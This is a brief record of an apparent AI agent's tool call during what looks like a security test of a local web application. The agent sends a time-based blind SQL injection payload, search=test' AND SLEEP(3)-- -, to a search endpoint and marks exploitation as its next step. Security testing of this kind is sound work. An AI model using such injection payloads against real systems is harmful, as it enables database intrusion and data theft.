# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 执行SLEEP时间盲注测试验证SQL注入

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察响应延迟是否≥3秒","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"search=test' AND SLEEP(3)-- -","show-request":"yes","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"human_readable_thought":"执行SLEEP时间盲注测试验证SQL注入","identifier":"sqli_time_blind_sleep","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

